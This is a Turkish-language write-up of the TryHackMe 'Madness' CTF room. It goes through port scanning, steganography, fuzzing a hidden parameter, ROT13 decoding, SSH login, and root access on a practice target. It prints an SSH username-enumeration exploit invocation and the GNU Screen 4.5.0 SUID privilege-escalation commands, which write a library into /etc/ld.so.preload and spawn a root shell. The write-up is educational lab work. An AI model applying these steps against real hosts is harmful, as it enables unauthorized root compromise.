# Madness — TryHackMe Write-up

Bu yazıda TryHackMe’nin Madness odasını nasıl çözdüğümü anlatıyorum. Alice Harikalar Diyarı temalı bu odada, basit görünen bir web sayfasının arkasında iki ayrı gizli ipucu buldum: biri bir resmin içinde şifrelenmiş bir şifre, diğeri de sessizce yüklenen başka bir görselde saklı bir kullanıcı adı. İkisini birleştirip SSH’a girdikten sonra da klasik bir SUID açığıyla root’a ulaştım. Aşağıda tüm süreci, takıldığım yerler dahil, adım adım paylaşıyorum.

## Adım 1: Port Taraması

İlk iş her zaman olduğu gibi nmap. Hedefte neler açık görelim diye standart bir tarama başlattım:

```
sudo nmap -sS -sV -sC -T4 -Pn 10.80.156.40
```

![nmap ilk tarama](/blogs/img/tryhackme_madness_writeup/01-nmap-ilk-tarama.png)

22 (SSH, OpenSSH 7.2p2) ve 80 (HTTP, Apache 2.4.18) açık çıktı. Arada gözden kaçan bir port olmasın diye bir de tüm port aralığını (`-p-`) taradım, aynı iki port çıktı, başka bir şey yok:

![nmap tüm portlar](/blogs/img/tryhackme_madness_writeup/02-nmap-tum-portlar.png)

Yani elimizde sadece web ve SSH var. O yüzden işe web'den başladım.

## Adım 2: Web Tarafına Giriş ve Banner'ın İçindeki Sürpriz

Tarayıcıdan 80 portuna gittiğimde karşıma standart bir Apache karşılama sayfası çıktı, ama adres çubuğunda `/index.php/login` gibi bir yol da vardı — demek ki arkada bir PHP uygulaması dönüyor:

![apache default page](/blogs/img/tryhackme_madness_writeup/03-apache-index-login.png)

Dizin taraması için dirsearch çalıştırdım:

```
dirsearch -u http://10.80.156.40
```

![dirsearch sonucu](/blogs/img/tryhackme_madness_writeup/04-dirsearch.png)

`/index.php`, `/index.php/login/` ve `/server-status` çıktı. Çok fazla bir şey yok ama en azından uygulamanın PHP tarafında login işi olduğunu doğruladım.

Bu arada, odanın kendi banner görselini (`resim.jpg` — yukarıdaki o gülümseyen "We're All Mad Here" afişi) indirip bir de onu exiftool'ladım, çünkü böyle temalı odalarda genelde ilk atılan görselin içine bir şeyler gizlenmiş oluyor:

```
exiftool resim.jpg
steghide extract -sf resim.jpg
```

![resim.jpg steghide](/blogs/img/tryhackme_madness_writeup/05-resim-jpg-steghide-sifre.png)

Beklediğim gibi çıktı: steghide boş bir passphrase ile dosyanın içinden bir `password.txt` çıkardı ve içinde **`*axA6GF8dP`** diye bir şifre vardı. Bunu not aldım.

## Adım 3: Bir Yan Yol — SSH Username Enumeration Denemesi

OpenSSH 7.2p2'nin bilinen bir açığı olduğunu hatırladım: CVE-2016-6210, timing farkına dayanan bir username enumeration zafiyeti. Exploit-db'den ilgili scripti buldum:

![exploit-db CVE-2016-6210](/blogs/img/tryhackme_madness_writeup/06-exploitdb-cve-2016-6210.png)

Bir wordlist ile denedim:

```
python3 40136.py 10.80.156.40 -U /usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt
```

![username enum çalıştırma](/blogs/img/tryhackme_madness_writeup/07-ssh-user-enum-calistirma.png)

`root`, `admin`, `adm`, `mysql` gibi birkaç kullanıcı için timing farkı işaretlendi ama bunlar klasik sistem kullanıcıları — gerçek kullanıcıyı bulmak için bu yol beni bir yere götürmedi. Bir kenara not edip web tarafına geri döndüm, çünkü asıl ipucunun orada olduğunu düşündüm.

## Adım 4: Tarayıcıdan Kaçan Bir Dosya — thm.jpg

Login sayfasını incelerken tarayıcının Network sekmesini açık tuttum, çünkü sayfanın arkasında sessizce yüklenen bir dosya olabilir diye düşündüm. Gerçekten de `thm.jpg` diye bir dosyanın `index.php` üzerinden çekildiğini gördüm:

![devtools network thm.jpg](/blogs/img/tryhackme_madness_writeup/08-devtools-network-thmjpg.png)

Dosyayı indirdim:

```
wget http://10.80.156.40/index.php/thm.jpg
```

![wget thm.jpg](/blogs/img/tryhackme_madness_writeup/09-wget-thmjpg.png)

Önce gerçekten bir JPEG mi diye hex editörle başına baktım fotoğrafın baytlarının sahte png baytları olduğunu fark edip gerçek jpeg degerleri ile değiştirdim:

![hex editor thm.jpg](/blogs/img/tryhackme_madness_writeup/10-hex-editor-thmjpg.png)

Sonra da resmi direkt açıp baktım:

![thm.jpg gizli dizin ipucu](/blogs/img/tryhackme_madness_writeup/11-thmjpg-gizli-dizin-ipucu.png)

Resmin altında "hidden directory /th1s_1s_h1dd3n" yazıyordu. Yani görsel resim olarak bir şey saklamıyor, direkt üzerine yazı eklenmiş bir ipucuymuş.

## Adım 5: Gizli Dizin ve "Secret" Bulmacası

Verilen yola gittim:

```
http://10.80.156.40/th1s_1s_h1dd3n/
```

![gizli dizin secret sayfası](/blogs/img/tryhackme_madness_writeup/12-gizli-dizin-secret-sayfasi.png)

Sayfa “Welcome! I have been expecting you! To obtain my identity you need to guess my secret!” diyordu. Sayfa kaynağında da bir yorum satırı vardı: secret’ın 0–99 arasında bir sayı olduğunu söylüyordu.Secret değerini bir parametre olarak düşündüm ve 0–99 arasında bir değer aldığını anladım. 100 ihtimali elle denememek için Burp Suite’in Repeater’ını kullanıp 0'dan 99'a kadar fuzz attım ve response uzunluklarına baktım:

![burp secret fuzzing](/blogs/img/tryhackme_madness_writeup/13-burp-secret-fuzzing.png)

Diğerlerinden farklı bir response boyutu veren değer **73** çıktı. Tarayıcıdan elle doğruladım:

```
http://10.80.156.40/th1s_1s_h1dd3n/?secret=73
```

![secret 73 manuel](/blogs/img/tryhackme_madness_writeup/14-secret-73-manuel.png)

"Urgh, you got it right! But I won't tell you who I am! y2RPJ4QaPF!B" yazıyordu. Enteresan bir string ama ilerleyen adımlarda asıl işimi gören şifre bu olmadı, kullanıcı adını bulmam gerekiyordu hâlâ.

## Adım 6: thm.jpg'nin İçindeki Gerçek Steghide Verisi

Bu kez steghide'ı `thm.jpg` üzerinde denedim (resim.jpg'den ayrı bir dosya, hatırlarsanız o sadece banner'dı):

```
steghide extract -sf thm.jpg
cat hidden.txt
```

![thm.jpg steghide kullanıcı adı](/blogs/img/tryhackme_madness_writeup/15-thmjpg-steghide-kullanici-adi.png)

Çıktı: "Fine you found the password! Here's a username: wbxre. I didn't say I would make it easy for you!" İşte asıl kullanıcı adı burada saklıymış — ama düz okunacak kadar kolay değilmiş, "işimi kolaylaştırmayacağını" söylüyor zaten.

## Adım 7: Yanlış Kullanıcı Adı ve ROT13 ile Çözüm

Elimdeki `wbxre` kullanıcı adıyla ve bulduğum şifrelerle SSH denedim ama olmadı:

```
ssh wbxre@10.80.156.40 -p 22
```

![ssh wbxre denied](/blogs/img/tryhackme_madness_writeup/16-ssh-wbxre-denied.png)

"Permission denied" aldım. Mesajdaki o "kolaylaştırmayacağım" lafı aklıma kodlanmış olabileceğini getirdi. `wbxre` harflerine baktığımda klasik bir ROT13 kalıbına benziyordu, CyberChef'e attım:

![cyberchef rot13](/blogs/img/tryhackme_madness_writeup/17-cyberchef-rot13.png)

`wbxre` → **`joker`**. 

## Adım 8: SSH ile Giriş ve User Flag

Gerçek kullanıcı adı `joker` olunca, banner'dan (`resim.jpg`) çıkan şifreyi denedim:

```
ssh joker@10.80.156.40 -p 22
# şifre: *axA6GF8dP
```

![ssh joker başarılı](/blogs/img/tryhackme_madness_writeup/18-ssh-joker-basarili.png)

Bu sefer girdi, Ubuntu 16.04.6 LTS karşıladı beni. User flagi aldım:

```
cat user.txt
```

![user flag](/blogs/img/tryhackme_madness_writeup/19-user-flag.png)

## Adım 9: Privilege Escalation — SUID Screen 4.5.0

Kullanıcı tarafı tamam, şimdi root'a geçmek lazım. Klasik SUID taramasıyla başladım:

```
find / -perm -4000 -type f 2>/dev/null
```

![suid screen bulma](/blogs/img/tryhackme_madness_writeup/20-suid-screen-bulma.png)

Çoğu standart binary arasında gözüme `/bin/screen-4.5.0` takıldı, bu normal bir dosya değil. `uname -r` ve `screen -v` ile sürümü doğruladım: GNU Screen 4.05.00. Bu sürümün bilinen bir privilege escalation açığı olduğunu hatırlayıp GitHub'da hazır bir exploit buldum (YasserREED'in `screen-v4.5.0-priv-escalate` reposu):

![screen exploit repo](/blogs/img/tryhackme_madness_writeup/21-screen-exploit-repo.png)

Script çalıştırıldığında `libhax.so` ve `rootshell` dosyalarını hazırlıyor, bunları hedef makineye taşımam gerekiyordu. Dosyaları joker kullanıcısıyla hedefe aktardıktan sonra, exploit'in anlattığı adımları `/etc` dizininde uyguladım:

```
cd /etc
umask 000
screen -D -m -L ld.so.preload echo -ne "\x0a/tmp/libhax.so"
screen -ls
/tmp/rootshell
```

![root flag](/blogs/img/tryhackme_madness_writeup/22-root-flag.png)

root olduğumu görüyorum ve /root dizinine geçip flag’i alıyorum:

```
cd /root
cat root.txt
```

## Kısaca Özet

Oda aslında iki paralel ipucu hattı kurmuş: biri banner resminde gizli şifre, diğeri web sayfasının arkasından sessizce yüklenen bir resimde gizli kullanıcı adı. İkisini bir araya getirmeden SSH'a giremiyordum, kullanıcı adı da düz okunacak şekilde değil ROT13 ile şifrelenmişti. Root tarafı ise klasik bir "eski sürüm SUID binary + public exploit" hikayesiydi.

**Öğrendiklerim:**
- Bir uygulamayı incelerken sadece sayfayı değil, tarayıcının Network sekmesini de açık tutmak kazandırıyor; arkada sessizce çekilen dosyalar olabiliyor.
- Steganografi odalarında "görsele bak" demek yetmiyor, hem `exiftool` hem `steghide extract` ikisini de denemek lazım, ve her görseli ayrı ayrı kontrol etmek gerekiyor (burada iki farklı resimde iki farklı veri saklıydı).
- Garip görünen bir string görünce direkt düz okumayla yetinmemek, basit şifreleme ihtimallerini (ROT13, Base64 vs.) denemek işe yarıyor.
- SUID taramasını atlamamak hâlâ en hızlı privesc yollarından biri; bulunca sürümü doğrulayıp public exploit aramak yeterli oluyor.
